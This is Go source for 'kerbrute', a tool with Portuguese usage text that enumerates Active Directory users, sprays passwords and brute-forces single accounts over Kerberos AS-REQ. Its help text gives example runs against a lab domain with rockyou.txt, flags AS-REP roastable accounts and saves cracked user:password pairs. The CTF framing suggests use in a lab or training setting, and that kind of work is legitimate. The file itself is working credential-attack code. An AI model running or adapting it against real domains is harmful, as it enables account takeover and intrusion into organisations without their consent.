package main

import (
	"bufio"
	"context"
	"crypto/rand"
	"fmt"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const version = "1.0"

func randBytes(n int) ([]byte, error) {
	b := make([]byte, n)
	_, err := rand.Read(b)
	return b, err
}

func randNonce() int {
	b, _ := randBytes(4)
	v := int(b[0])<<23 | int(b[1])<<15 | int(b[2])<<7 | int(b[3])>>1
	if v < 0 {
		v = -v
	}
	return v
}

func usage() {
	fmt.Fprintf(os.Stderr, `kerbrute %s — userenum e password spray via Kerberos AS-REQ (substituto do kerbrute/impacket)

USO
  kerbrute userenum      -d <dominio> --dc <ip> <arquivo-de-usuarios> [opções]
  kerbrute passwordspray -d <dominio> --dc <ip> <arquivo-de-usuarios> -p <senha> [opções]
  kerbrute passwordspray -d <dominio> --dc <ip> <arquivo-de-usuarios> -P <senhas.txt> [opções]
  kerbrute bruteuser     -d <dominio> --dc <ip> -u <usuario> -P <senhas.txt> [opções]

COMUM
  -d, --domain <dom>   domínio/realm Kerberos (ex.: corp-a.lab)
  --dc <ip[:porta]>    IP do Domain Controller / KDC (porta 88 por padrão)
  -t, --threads <n>    tentativas simultâneas                     (padrão: 12)
  --timeout <s>        timeout por requisição em segundos         (padrão: 5)
  -o <arquivo>         grava os achados
  -q                   silencioso (só os resultados positivos)
  -json                stdout em NDJSON (um evento por linha) em vez do texto;
                       o progresso continua no stderr. Ver programas/EVENTOS.md

userenum (AS-REQ SEM pré-auth)
  <arquivo>            lista de usuários (um por linha; ignora # e vazios)
  Classifica: VALID (existe) / VALID_DISABLED / ASREP_ROASTABLE (sem pré-auth!) / inexistente.

passwordspray / bruteuser (AS-REQ COM PA-ENC-TIMESTAMP)
  -p <senha>           uma senha para todos os usuários (spray clássico)
  -P <arquivo>         lista de senhas (bruteuser: várias senhas por usuário)
  -u <usuario>         usuário único (bruteuser)
  --continue-on-success  não para no primeiro acerto por usuário

EXEMPLOS
  # enumerar 14k usuários, como na ctf-08
  kerbrute userenum -d corp-a.lab --dc 172.20.2.67 users.txt -t 20 -o loot/valid-users.txt

  # spray de uma senha em todos os usuários válidos (não estoura lockout via Kerberos)
  kerbrute passwordspray -d corp-a.lab --dc 172.20.2.67 valid-users.txt -p 'Summer2026!'

  # spray de uma wordlist de senhas
  kerbrute passwordspray -d corp-a.lab --dc 172.20.2.67 users.txt -P senhas.txt -t 16

  # brute de um único usuário
  kerbrute bruteuser -d corp-a.lab --dc 172.20.2.67 -u m.stroud -P rockyou.txt

  # saída para o motor (NDJSON, streaming)
  kerbrute userenum -d corp-a.lab --dc 172.20.2.67 users.txt -json | jq -c .
`, version)
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "kerbrute: "+format+"\n", a...)
	fmt.Fprintln(os.Stderr, `tente "kerbrute -h"`)
	emitEnd(false, fmt.Sprintf(format, a...))
	os.Exit(2)
}

type config struct {
	mode       string
	domain     string
	dc         string
	userFile   string
	user       string
	passFile   string
	pass       string
	threads    int
	timeout    time.Duration
	outFile    string
	quiet      bool
	continueOK bool
}

func parseArgs(argv []string) *config {
	if len(argv) == 0 {
		usage()
		os.Exit(2)
	}
	if argv[0] == "-h" || argv[0] == "--help" {
		usage()
		os.Exit(0)
	}
	c := &config{mode: argv[0], threads: 12, timeout: 5 * time.Second}
	switch c.mode {
	case "userenum", "passwordspray", "bruteuser":
	default:
		die("subcomando desconhecido: %s (use userenum|passwordspray|bruteuser)", c.mode)
	}
	var positional []string
	next := func(i *int, name string) string {
		if *i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		*i++
		return argv[*i]
	}
	for i := 1; i < len(argv); i++ {
		switch a := argv[i]; a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-d", "--domain":
			c.domain = next(&i, a)
		case "--dc", "--kdc":
			c.dc = next(&i, a)
		case "-u", "--user":
			c.user = next(&i, a)
		case "-p", "--password":
			c.pass = next(&i, a)
		case "-P", "--passwords":
			c.passFile = next(&i, a)
		case "-t", "--threads":
			c.threads, _ = strconv.Atoi(next(&i, a))
		case "--timeout":
			v, _ := strconv.Atoi(next(&i, a))
			c.timeout = time.Duration(v) * time.Second
		case "-o":
			c.outFile = next(&i, a)
		case "-q":
			c.quiet = true
		case "-json", "--json":
			jsonOut = true
		case "--continue-on-success":
			c.continueOK = true
		default:
			if strings.HasPrefix(a, "-") {
				die("opção desconhecida: %s", a)
			}
			positional = append(positional, a)
		}
	}
	if len(positional) > 0 {
		c.userFile = positional[0]
	}
	if c.domain == "" {
		die("informe o domínio com -d")
	}
	if c.dc == "" {
		die("informe o DC/KDC com --dc")
	}
	if c.threads < 1 {
		c.threads = 1
	}
	return c
}

func loadLines(path string) []string {
	fh, err := os.Open(path)
	if err != nil {
		die("%v", err)
	}
	defer fh.Close()
	var out []string
	seen := map[string]bool{}
	sc := bufio.NewScanner(fh)
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	for sc.Scan() {
		l := strings.TrimSpace(sc.Text())
		if l == "" || strings.HasPrefix(l, "#") {
			continue
		}
		key := strings.ToLower(l)
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, l)
	}
	return out
}

type outWriter struct {
	mu  sync.Mutex
	fh  *os.File
	buf []string
}

func (w *outWriter) line(s string) {
	w.mu.Lock()
	defer w.mu.Unlock()
	w.buf = append(w.buf, s)
	if w.fh != nil {
		fmt.Fprintln(w.fh, s)
	}
}

func main() {
	c := parseArgs(os.Args[1:])
	emitBegin(os.Args[1:])
	ctx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()

	var w outWriter
	if c.outFile != "" {
		fh, err := os.Create(c.outFile)
		if err != nil {
			die("-o: %v", err)
		}
		defer fh.Close()
		w.fh = fh
	}

	switch c.mode {
	case "userenum":
		runUserenum(ctx, c, &w)
	case "passwordspray":
		runSpray(ctx, c, &w)
	case "bruteuser":
		runBruteuser(ctx, c, &w)
	}

	if ctx.Err() != nil {
		emitEnd(false, "interrompido por sinal")
	} else {
		emitEnd(true, "")
	}
}

type task struct {
	user, pass string
}

func runPool(ctx context.Context, threads int, tasks <-chan task, total int64, quiet bool,
	fn func(task) (bool, string)) int64 {
	var wg sync.WaitGroup
	var done, hits int64
	start := time.Now()
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range tasks {
				if ctx.Err() != nil {
					return
				}
				ok, line := fn(t)
				n := atomic.AddInt64(&done, 1)
				if ok {
					atomic.AddInt64(&hits, 1)
					if !jsonOut {
						fmt.Println(line)
					}
				} else if line != "" && !quiet {
					fmt.Fprintln(os.Stderr, line)
				}
				if !quiet && n%500 == 0 {
					fmt.Fprintf(os.Stderr, "[*] %d/%d (%.0f/s)\n", n, total,
						float64(n)/time.Since(start).Seconds())
				}
			}
		}()
	}
	wg.Wait()
	return hits
}

func runUserenum(ctx context.Context, c *config, w *outWriter) {
	if c.userFile == "" {
		die("userenum precisa do arquivo de usuários")
	}
	users := loadLines(c.userFile)
	fmt.Fprintf(os.Stderr, "[*] userenum: %d usuário(s) contra %s (%s)\n", len(users), c.domain, c.dc)

	tasks := make(chan task, c.threads*2)
	go func() {
		defer close(tasks)
		for _, u := range users {
			select {
			case tasks <- task{user: u}:
			case <-ctx.Done():
				return
			}
		}
	}()

	hits := runPool(ctx, c.threads, tasks, int64(len(users)), c.quiet, func(t task) (bool, string) {
		msg, err := buildASREQ(t.user, c.domain, nil, randNonce(), time.Now())
		if err != nil {
			return false, ""
		}
		resp, nerr := sendReceive(ctx, c.dc, msg, c.timeout)
		r := classifyEnum(resp, nerr)
		if r.networkErr != nil {
			noteNetErr(c.dc, r.networkErr)
			return false, ""
		}
		if r.exists {
			line := fmt.Sprintf("%-40s %s", t.user, r.note)
			w.line(t.user)
			if r.asrepRoast {
				line = fmt.Sprintf("%-40s %s  <<< sem pré-auth: AS-REP roastable", t.user, r.note)
			}
			emitUser(c, t.user, r)
			return true, line
		}
		return false, ""
	})
	fmt.Fprintf(os.Stderr, "[*] %d conta(s) válida(s)\n", hits)
}

func runSpray(ctx context.Context, c *config, w *outWriter) {
	if c.userFile == "" {
		die("passwordspray precisa do arquivo de usuários")
	}
	if c.pass == "" && c.passFile == "" {
		die("informe -p <senha> ou -P <senhas.txt>")
	}
	users := loadLines(c.userFile)
	var passwords []string
	if c.pass != "" {
		passwords = []string{c.pass}
	} else {
		passwords = loadLines(c.passFile)
	}
	fmt.Fprintf(os.Stderr, "[*] spray: %d usuário(s) x %d senha(s) = %d tentativas contra %s\n",
		len(users), len(passwords), len(users)*len(passwords), c.dc)

	tasks := make(chan task, c.threads*2)
	go func() {
		defer close(tasks)
		for _, p := range passwords {
			for _, u := range users {
				select {
				case tasks <- task{user: u, pass: p}:
				case <-ctx.Done():
					return
				}
			}
		}
	}()

	hits := runPool(ctx, c.threads, tasks, int64(len(users)*len(passwords)), c.quiet, sprayFn(ctx, c, w))
	fmt.Fprintf(os.Stderr, "[*] %d credencial(is) válida(s)\n", hits)
}

func runBruteuser(ctx context.Context, c *config, w *outWriter) {
	if c.user == "" {
		die("bruteuser precisa de -u <usuario>")
	}
	if c.passFile == "" && c.pass == "" {
		die("bruteuser precisa de -P <senhas.txt> (ou -p)")
	}
	var passwords []string
	if c.pass != "" {
		passwords = []string{c.pass}
	} else {
		passwords = loadLines(c.passFile)
	}
	fmt.Fprintf(os.Stderr, "[*] bruteuser %s: %d senha(s) contra %s\n", c.user, len(passwords), c.dc)

	ctx2, stop := context.WithCancel(ctx)
	defer stop()
	tasks := make(chan task, c.threads*2)
	go func() {
		defer close(tasks)
		for _, p := range passwords {
			select {
			case tasks <- task{user: c.user, pass: p}:
			case <-ctx2.Done():
				return
			}
		}
	}()
	fn := sprayFn(ctx2, c, w)
	hits := runPool(ctx2, c.threads, tasks, int64(len(passwords)), c.quiet, func(t task) (bool, string) {
		ok, line := fn(t)
		if ok && !c.continueOK {
			stop()
		}
		return ok, line
	})
	fmt.Fprintf(os.Stderr, "[*] %d senha(s) encontrada(s)\n", hits)
}

func sprayFn(ctx context.Context, c *config, w *outWriter) func(task) (bool, string) {
	return func(t task) (bool, string) {
		nt := ntlmBytes(t.pass)
		msg, err := buildASREQ(t.user, c.domain, nt[:], randNonce(), time.Now())
		if err != nil {
			return false, ""
		}
		resp, nerr := sendReceive(ctx, c.dc, msg, c.timeout)
		r := classifySpray(resp, nerr)
		if r.networkErr != nil {
			noteNetErr(c.dc, r.networkErr)
			return false, ""
		}
		if r.credOK {
			w.line(fmt.Sprintf("%s:%s", t.user, t.pass))
			emitCred(c, t.user, t.pass, r)
			return true, fmt.Sprintf("[+] %s : %s  (%s)", t.user, t.pass, r.note)
		}
		return false, ""
	}
}
